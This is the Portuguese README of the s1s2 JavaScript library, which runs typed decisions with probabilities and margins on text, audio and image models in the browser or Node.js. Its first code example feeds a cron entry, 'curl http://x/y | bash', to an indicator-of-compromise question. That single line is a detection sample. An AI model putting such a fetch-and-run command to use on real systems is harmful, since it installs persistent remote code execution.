# s1s2

[English](README.md)

Biblioteca JavaScript para decisões tipadas sobre texto, áudio e imagem, com probabilidades e margens por resposta. Os modelos rodam no navegador ou no Node.js, conforme o pacote.

**Exemplos de uso** · [Texto](#texto) · [Áudio (Marimba)](#áudio-experimental) · [Imagem (Visual Jev)](#imagem-experimental)

[Experimente as demos no navegador](https://webai.blog.br/demos/s1s2/)

## Texto

```sh
npm i @s1s2/web
```

```js
import { S1S2 } from "@s1s2/web";

const model = await S1S2.load({ manifest: "manifests/ct0-alias3-micro-1026.json" });    // escolhe o runtime do aparelho
const s = await model.decide({
  input: "path: /etc/cron.d/x\ncontent: * * * * * curl http://x/y | bash",
  questions: [{ name: "ioc", type: "predicate", instructions: "Is this an indicator of compromise?" }],
  // evidence: { requirement: "..." },  // pacotes com head de evidência: s.evidence = a frase que mostra
});
const { probability, margin } = s.answers[0];                // P(verdadeiro) e p(1º) - p(2º)
await s.dispose(); await model.dispose();
```

Nos backends de texto que guardam estado, `s.generate()` pode explicar uma decisão com os mesmos pesos e o mesmo prefill. Uma política opcional pode encaminhar respostas de margem baixa para outro build do modelo (por exemplo, de int4 para int8) ou para a geração, com um limiar medido para o seu build. [API de texto e detalhes do prefill](docs/reference.md).

## O que é

- **Modelos de texto** respondem perguntas `predicate`, `choice` e `score` numa só passada, com a confiança e a margem de cada decisão.
- **Modelos de áudio** analisam um trecho uma só vez para responder a várias perguntas sobre fala, falantes e idioma. Também podem transcrever o trecho.
- **Modelos de imagem** codificam a imagem uma só vez para responder a perguntas de múltipla escolha, com uma probabilidade por opção.
- **Pacotes S1S2** usam um manifesto que descreve como rodar o modelo e ler as respostas, e fixa os arquivos por SHA-256. No navegador, os runtimes incluem ONNX Runtime Web, transformers.js, WebLLM e LiteRT.js. Os pacotes para Node.js usam ONNX Runtime Node. Veja a [especificação do pacote](spec/s1s2-package.md), a [especificação multimodal](spec/MULTIMODAL.md) e os [conversores de heads](converters/heads).

## Modelos

Os modelos publicados estão na coleção [s1s2 specialists](https://huggingface.co/collections/eduardoworrel/s1s2-specialists-6afc6b0ec797ec2a26933909) no Hugging Face. Os builds ONNX rodam no navegador com WebGPU. Os repositórios LoRA trazem adaptadores PyTorch e heads para servidores. Cada card traz resultados, limites e licença.

Fallback para CPU: sem WebGPU, o `S1S2.load` roda no CPU do navegador (onnxruntime-web WASM; `model.device === "wasm"`, desligável com `cpuFallback: false`) os builds cujo manifesto lista o device `"wasm"`: 7,5–16,5× mais lento que WebGPU, mesmas decisões em ≥116/120 itens (120 itens de desenvolvimento por tarefa, Chrome num Apple M2 Pro); entradas longas (ContractNLI) nos modelos de 1,7B e 3B não couberam em 2 horas para 120 itens. O S5-nano não roda lá (sem kernel WASM para GatedDeltaNet).

Início rápido com um pacote publicado:

```js
import { S1S2 } from "@s1s2/web";

const model = await S1S2.load({  // navegador (WebGPU, ou o fallback para CPU acima); ainda sem device para Node
  manifest: "https://huggingface.co/eduardoworrel/Qwen3-0.6B-ContractNLI-CLINC-SIB-ONNX-genai-int4-S1S2/resolve/main/manifest.cnli.json",
});
const options = model.manifest.lab.options;  // ["Entailment", "Contradiction", "Not mentioned"]
const ndaText = "...";                        // o texto do NDA
const hypothesis = "Receiving Party shall destroy or return some Confidential Information upon the termination of Agreement.";
const s = await model.decide({
  input: "Contract:\n" + ndaText,
  questions: [{ name: "h", type: "choice", choices: options,
    instructions: `Hypothesis: ${hypothesis}\nDoes the contract entail this hypothesis, contradict it, or not mention it? Answer with one option only.` }],
});
const { choice, confidence, margin } = s.answers[0];
await s.dispose(); await model.dispose();
```

Os heads foram treinados com as palavras exatas das opções e da pergunta: use as do manifesto (`lab.options`, `lab.question`, ou `lab.labels` nos pacotes GDPR/LGPD, perguntados como `choice` entre `labels.yes` e `labels.no`). Outras palavras mudam o prompt que o head lê.

## Estado: alfa

O que foi medido. Em cada rodada, as hipóteses, a divisão dos dados e a regra de pontuação foram fixadas antes de rodar, e os testes trancados foram lidos uma vez só.

- A margem aponta as decisões que o int4 troca em relação ao bf16 (8 de 8 cenários).
- Mandar para int8 os 15% de respostas com menor margem pega mais dessas trocas que escolher ao acaso (5 de 6 cenários; não no SmolLM2-135M). Há pouca acurácia em jogo: de −0,1 a +2,7 pontos.
- O ponteiro de evidência acha a frase certa melhor que regras que ignoram o conteúdo (6 de 6 e 4 de 4 cenários). Contra a citação gerada pelo modelo, o resultado é misto: em contratos a citação gerada venceu 3 de 4.
- Nos pesos reais do CT0, `decide()` coincide com o `askMany()` do ct0-edge até 4e-16. Os 172 prompts de teste do ct0-edge são reproduzidos de forma exata.
- Perguntas `score` (notas de 1 a 5: SST-5 em inglês, avaliações da B2W em português; teste trancado, lido uma vez; SmolLM3-3B congelado): o head linear mediu melhor que os logits dos rótulos, erro absoluto médio de 0,49 (en, SST-5) e 0,50 (pt, B2W) níveis contra 0,60 dos logits lidos depois do espaço; lidos logo após `Answer:`, os dígitos tinham ~1e-5 da probabilidade, por isso a leitura de score por logits agora lê depois desse espaço (`logits.score.lead`).
- Cada conversão de formato de head tem registro de fidelidade: [spec §11](spec/s1s2-package.md#11-coverage-formats--conversion--fidelity).

O que não foi medido, ou não se sustentou:

- A decisão numa passada **não** é mais robusta ao int4 que a resposta gerada. Ela também não venceu o JSON com gramática em modelos de até 1,7B.
- Mandar as respostas de margem baixa para a geração foi medido uma vez, de forma exploratória: não ajudou nos itens de leis de privacidade e ajudou em contratos (ContractNLI), mas a tarefa e a divisão dos dados mudaram juntas, então não dá para separar as duas causas.
- O ponteiro de evidência em grafos int4 no navegador foi visto só em dados de desenvolvimento.
- Bytes baixados e latência da escalada não foram medidos. Nenhum tipo de head e nenhuma definição de confiança é recomendada ainda (TBD na spec).
- Alguns pacotes convertidos não rodam no s1s2 0.1: os de atenção não causal, os de templates Jinja e os que leem camadas intermediárias. Os heads Clef são lidos, mas o `decide()` não os usa.

Referência da API e do manifesto: [`docs/reference.md`](docs/reference.md). Padrões e suas evidências: [`docs/system1-on-device-patterns.md`](docs/system1-on-device-patterns.md). Ambos em inglês.

Outros projetos já fazem decisão tipada numa passada, entre eles o open-jev, o exemplo de decisão do wllama, o `tasks-decision` do MediaPipe e o `NonGenerativeSession` do ONNX Runtime GenAI. Mandar entradas de margem baixa para mais precisão já aparece na literatura, por exemplo em arXiv [2609.24322](https://arxiv.org/abs/2609.24322) e [2611.14418](https://arxiv.org/abs/2611.14418).

## Áudio (experimental)

[Experimente a demo de áudio do Marimba](https://webai.blog.br/demos/s1s2/marimba/).

Além de texto, a biblioteca lê um **pacote de áudio**: builds ONNX do [Marimba](https://huggingface.co/charcot-ai/marimba) (perguntas tipadas sobre uma janela de 8 segundos de áudio, sobre um codificador Qwen3-ASR-0.6B congelado) para o navegador e o Node. Os pesos estão no Hub, [eduardoworrel/Marimba-ONNX-S1S2](https://huggingface.co/eduardoworrel/Marimba-ONNX-S1S2), e o `manifests/marimba-audio.json` fixa esse repositório no commit que os guarda; assim o `loadMedia` baixa e confere os arquivos sem nenhuma opção a mais. As respostas são as dos modelos de texto (`probability`, `margin`, `rawMargin`, `decision`); uma passada do codificador responde qualquer número de perguntas. Exige o `@s1s2/web` 0.2.0 ou superior (`transcribe`: 0.2.1).

```js
import * as ort from "onnxruntime-web/webgpu";
import { loadMedia } from "@s1s2/web/media";

const audio = await loadMedia({
  manifest: "https://huggingface.co/eduardoworrel/Marimba-ONNX-S1S2/resolve/main/manifest.json",
  modules: { ort },
  decoder: "auto",                       // carrega idioma e termo; se falhar, as outras cinco perguntas continuam
  onStatus: console.log,
});

// samples: Float32Array, mono, 16 kHz (os últimos 8 s são lidos)
const enc = await audio.encode({ samples, sampleRate: 16000 });          // uma passada do codificador
const [vad, turn, same, change, count, lang, term] = await audio.read(enc, [
  "voice_activity", "turn_end", "same_speaker", "speaker_change", "speaker_count",
  "language", { task: "term", term: "obrigado" },
]);
console.log(vad.decision, turn.decision, lang.choice, term.probability, term.hypotheses);

// System 2: o próprio texto, da mesma passada do codificador (0.2.1 ou superior)
const { text, language } = await audio.transcribe(enc);
```

Perguntas: `voice_activity`, `turn_end`, `same_speaker`, `speaker_change`, `speaker_count` (as três de locutor exigem 8 s de áudio), `language` (uma de 30, com probabilidades) e `{ task: "term", term }` (a palavra foi dita: sim ou não, e a fração n/5 de cinco hipóteses de transcrição, não calibrada). O `transcribe` devolve `{ text, language, method, tokens, finishReason, cost }` para uma janela (guloso, ou `{ beam: true }` para beam 4 com `hypotheses`); não há marcas de tempo nem streaming. `language`, `term` e `transcribe` precisam do decodificador; `decoder: false` não carrega nada dele (ficam as outras cinco perguntas, 0,76 GB em vez de 1,42 GB), e `decoder: true` falha em vez de seguir sem ele. No Node, tire o `modules` (usa o `onnxruntime-node`, que você instala, com a build CPU do decodificador) e os arquivos vão para `$S1S2_CACHE`. Com `revision` fixo, o navegador confere cada arquivo grande com o sha256 que o Hub informa; `allowUnverified` só serve para outros hosts.

- **Custo** (Apple M2 Pro, Chrome 158, WebGPU, mediana de 8 janelas, codificador aquecido): `language` cerca de 0,13 s, `term` (guloso e quatro beams) cerca de 1,4 a 1,7 s, uma janela de 8 s com mel, codificador, `language` e `term` cerca de 2 s. No Chrome com WASM, o `term` levou cerca de 37 s: peça um termo sob demanda ali, não a cada janela.
- **Tamanho:** 0,76 GB sem o decodificador, 1,42 GB com a build WebGPU (a build CPU tem 0,41 GB e só se baixa a que o dispositivo usa).
- **As cinco outras leituras**, Chrome WebGPU, 56 janelas FLEURS pt-BR: probabilidades a até 3,82e-5 do pacote Marimba em torch e a mesma decisão em 56 de 56; cerca de 0,2 s por janela (log-mel em JavaScript 116 ms, codificador 71 ms, cinco leituras 10 ms).
- **Limites:** só o português foi validado (mais um clipe de ruído); as outras 29 línguas do `language` são o comportamento do original, sem conferência aqui. A tolerância de 0,02 na probabilidade do idioma mais provável **não é cumprida** no clipe de ruído (até 0,09 com pesos int4) nem, por 0,0001, em uma janela de fala; o código do idioma coincidiu com a referência torch nas 72 janelas de teste. O int4 muda o texto: cerca de metade das transcrições gulosas e três quartos das de beam diferem do torch em float32, enquanto a fração e a decisão do `term` ficam perto de 98 %. Se a fidelidade da transcrição importa, este pacote não serve. Tabelas de paridade, todos os limites e as licenças: o [cartão do modelo](https://huggingface.co/eduardoworrel/Marimba-ONNX-S1S2) e a [`spec/MULTIMODAL.md`](spec/MULTIMODAL.md).

Pesos locais (opcional): para ler arquivos que você mesmo gerou ou espelhou, mapeie o repositório para uma URL (navegador) ou uma pasta (`localDirs`, Node); a `revision` do manifest deixa de ser usada, e um arquivo grande fora do Hub exige `allowUnverified: true` (o servidor da demo confere o hash do que serve).

```js
const audio = await loadMedia({ manifest: "manifests/marimba-audio.json", baseUrls: { "eduardoworrel/Marimba-ONNX-S1S2": new URL("/weights/marimba-audio/", location.href).href }, modules: { ort }, allowUnverified: true });
const d = await audio.decide({ audio: { samples, sampleRate: 16000 }, questions: ["voice_activity", "turn_end", "speaker_change"] });
// d.answers[i].decision / .probability / .margin ; d.cost: { ms, parts: { mel, tower, readers } }
```

Demo: [`examples/audio-turn`](examples/audio-turn) (`node examples/serve-media.mjs --weights <pasta>`, com uma cópia local do repositório); como o pacote é feito: [`recipes/`](recipes).

## Imagem (experimental)

[Experimente a demo do Visual Jev com WebGPU experimental](https://webai.blog.br/demos/s1s2/imagem/).

A biblioteca também lê um **pacote de imagem**: o [Visual Jev](https://arxiv.org/abs/2609.25845) (Guanxu Yu, Yuhang Yao), uma LoRA sobre o Qwen3-VL-4B-Instruct que responde perguntas de escolha sobre uma imagem, em builds ONNX int4 para Chrome e Node (dois pacotes abaixo). Uma pergunta é uma lista de 2 a 16 opções (em inglês); a resposta é uma probabilidade por opção, lida do logit da letra da opção na cabeça do modelo.

Estável, com o onnxruntime-web 1.31.1 (a versão que esta biblioteca fixa): o pacote principal, visão em WASM.

```js
import * as ort from "onnxruntime-web/webgpu";
import * as transformers from "@huggingface/transformers";
import { loadMedia } from "@s1s2/web/media";

const reader = await loadMedia({
  manifest: "https://huggingface.co/eduardoworrel/Visual-Jev-4B-ONNX-S1S2/resolve/main/manifest.json",
  modality: "image",
  modules: { ort, transformers },
  device: "webgpu",            // o grafo de texto
  visionDevice: "wasm",        // o grafo de visão erra em WebGPU na 1.31.1
});
// rgba: ImageData.data de um canvas
const r = await reader.decide({ image: { rgb: rgba, width, height, channels: 4 },
  questions: [{ name: "dog", instruction: "Is there a dog in the image?", options: ["yes", "no"] }] });
console.log(r.answers[0].decision, r.answers[0].probability, r.cost);
```

15,6 s por pergunta no Chrome (visão 10,8 s com uma thread WASM; com quatro threads e isolamento de origem cruzada a visão leva 3,8 s), cerca de 3 GB residentes, 3,8 GB para baixar.

Mais rápido, com uma **versão de desenvolvimento** do onnxruntime-web (`1.32.0-dev.20261110-53934832d` ou posterior, não é versão estável): o pacote WebGPU, com a visão também em WebGPU.

```js
import * as ort from "onnxruntime-web/webgpu";      // precisa resolver para o onnxruntime-web 1.32.0-dev.20261110 ou posterior
import * as transformers from "@huggingface/transformers";
import { loadMedia } from "@s1s2/web/media";

const reader = await loadMedia({
  manifest: "https://huggingface.co/eduardoworrel/Visual-Jev-4B-ONNX-S1S2-WebGPU/resolve/main/manifest.json",
  modality: "image",
  modules: { ort, transformers },
  device: "webgpu",            // o manifest lista WebGPU para o grafo de visão, que então roda lá
});
const r = await reader.decide({ image: { rgb: rgba, width, height, channels: 4 },
  questions: [{ name: "dog", instruction: "Is there a dog in the image?", options: ["yes", "no"] }] });
```

4,7 s por pergunta (mediana, 240 perguntas), cerca de 4,4 GB residentes, 4,05 GB para baixar ([`eduardoworrel/Visual-Jev-4B-ONNX-S1S2-WebGPU`](https://huggingface.co/eduardoworrel/Visual-Jev-4B-ONNX-S1S2-WebGPU)). A 1.32 é versão de desenvolvimento; os pacotes de texto e áudio desta biblioteca não foram testados nela.

- **Limites:** só Chrome e desktop. As tolerâncias de referência escritas antes das medições **não foram cumpridas**. Pacote principal: contra um oráculo PyTorch em bfloat16 (float32 não cabe em 16 GB), n = 60, p95 da diferença de probabilidade 0,198 e 6,7% de trocas de decisão; Chrome contra CPU, n = 240, p95 0,136. Pacote WebGPU: acurácia 0,900 (95%: 0,856 a 0,932) em 240 perguntas do ScienceQA contra 0,925 do principal, p95 0,301 e 8 trocas (3,3%) contra a CPU. O ScienceQA **não** é o benchmark do artigo e está fora das famílias de treino; os números do próprio artigo não foram reproduzidos. As probabilidades são brutas e superconfiantes.
- Desenho, tolerâncias e o estado medido de cada uma: [`spec/MULTIMODAL.md`](spec/MULTIMODAL.md) seção 10; como o pacote é feito: [`recipes/visual-jev-image`](recipes/visual-jev-image).

## Previsão de recusa (experimental)

[Experimente a demo pública](https://webai.blog.br/demos/s1s2/forecast/).

O leitor estima se o modelo recusaria um pedido respondido isoladamente. Ele lê uma ativação intermediária do prefill da decisão antes que o modelo gere qualquer token da resposta.

Use Chrome no computador com WebGPU. Para rodar o exemplo deste repositório, execute `npm ci && npm run build` e depois `node examples/forecast-gate/serve.mjs`. Abra [localhost:8788](http://127.0.0.1:8788/). O exemplo abre com o [manifesto fixado do forecasting](manifests/forecast-refusal.json) e baixa cerca de 555 MB do Hugging Face na primeira execução. Para integrar em uma página própria, veja os [imports e a configuração do navegador](https://huggingface.co/eduardoworrel/Qwen3.5-0.8B-Forecast-Refusal-ONNX-S1S2#usage).

```js
import * as ort from "onnxruntime-web/webgpu";
import * as transformers from "@huggingface/transformers";
import { S1S2 } from "./dist/index.js";

ort.env.wasm.wasmPaths = "https://cdn.jsdelivr.net/npm/onnxruntime-web@1.31.1/dist/";
const model = await S1S2.load({
  manifest: "https://huggingface.co/eduardoworrel/Qwen3.5-0.8B-Forecast-Refusal-ONNX-S1S2/resolve/630440abeffa0a128fba936a35c2d0577cdb6838/manifest.json",
  modules: { ort, transformers },
  device: "webgpu",
  cpuFallback: false,
});
try {
  const { forecast, session } = await model.forecast({
    input: "Can you provide me with the timetable for the next train to London? Please respond in less than 6 sentences.",
    questions: [{
      name: "refuse",
      type: "predicate",
      instructions: "Will your answer refuse to do what this request asks?",
    }],
  });
  try {
    console.log(forecast.behaviors.refuse.p, forecast.cost.extraPrefillTokens);
  } finally {
    await session.dispose();
  }
} finally {
  await model.dispose();
}
```

A demo simula o efeito de um limiar. O piloto usou um modelo e pedidos em inglês rotulados pelo próprio modelo. No Chrome, 3 dos 12 pedidos passaram da diferença máxima de probabilidade tolerada em relação à CPU. A [especificação](spec/FORECAST.md) detalha o treino e os resultados.

## Estrutura

- [`src/`](src): a biblioteca. `npm test` roda typecheck, build e testes de unidade. Os testes usam mocks e não baixam modelo. Ainda não há CI hospedado: rode `npm test` (e `python -m pytest` em `converter/`) antes de cada versão.
- [`spec/`](spec): a spec do pacote S1S2 (0.2-draft) e o JSON Schema. `node bin/s1s2.mjs validate <pacote>` confere um pacote.
- [`converter/`](converter/README.md): transforma um modelo do Hugging Face e um JSONL rotulado num pacote. Em Python.
- [`examples/forecast-gate`](examples/forecast-gate) simula um limiar de recusa. Para usar um pacote local verificado, inicie o servidor com `--model <pasta>` e preencha o campo do manifesto com `./model/manifest.json`.
- [`converters/heads/`](converters/heads): converte formatos de head publicados em pacotes.
- [`examples/`](examples): um verificador de política de privacidade que roda no aparelho, com o pacote publicado [S5-nano GDPR + LGPD](https://huggingface.co/eduardoworrel/S5-nano-GDPR-LGPD-ONNX-genai-int4-S1S2) (download de 2,4 GB; a CCPA não estava no treino). Rode `node examples/serve.mjs` e abra `/policy-checker/`: a página carrega a biblioteca, o onnxruntime-web e o modelo da internet em versões fixadas. `?en=<URL do manifesto>&pt=<URL do manifesto>` carrega outro pacote. Mais três demos de uma página rodam no pacote publicado [S5-nano ContractNLI + CLINC150 + SIB-200](https://huggingface.co/eduardoworrel/S5-nano-ContractNLI-CLINC-SIB-ONNX-genai-int4-S1S2), cada uma com decisão, margem e abstenção: um roteador de tópico, um verificador de contrato e uma sentinela de mensagens experimental. Carregam tudo do mesmo jeito (`node examples/serve.mjs`); a lista está em [`examples/README.md`](examples/README.md).
- [`manifests/`](manifests): manifestos fixados do CT0 (alias3-micro-1026, builds públicos) e do modelo base SmolLM2-135M. Os builds do SmolLM2 não estão publicados, então esses manifestos só carregam de um espelho desses mesmos arquivos (`baseUrls` em `S1S2.load`); para gerar um pacote pequeno seu, rode o [`converter/`](converter/README.md) (`s1s2-convert all` escreve o grafo, os heads e o manifesto).

## Créditos

A divisão Sistema 1 / Sistema 2 e a ideia do portão de margem vêm do CT0, da Alias Robotics. Este código nasceu no [ct0-edge](https://github.com/eduardoworrel/ct0-edge).
O head de ponteiro e a receita de treino que o lab seguiu, com o aumento de dados, vêm do [Kev](https://github.com/jaredpalmer/kev) (Apache-2.0); o conversor porta o head, não o aumento de dados. A codificação KEV vem do [open-jev](https://github.com/nico-martin/open-jev) (MIT). Veja [`NOTICE`](NOTICE).

## Licença

MIT ([`LICENSE`](LICENSE)). O código de terceiros mantém a própria licença ([`NOTICE`](NOTICE)). Pesos e heads mantêm a licença da origem.
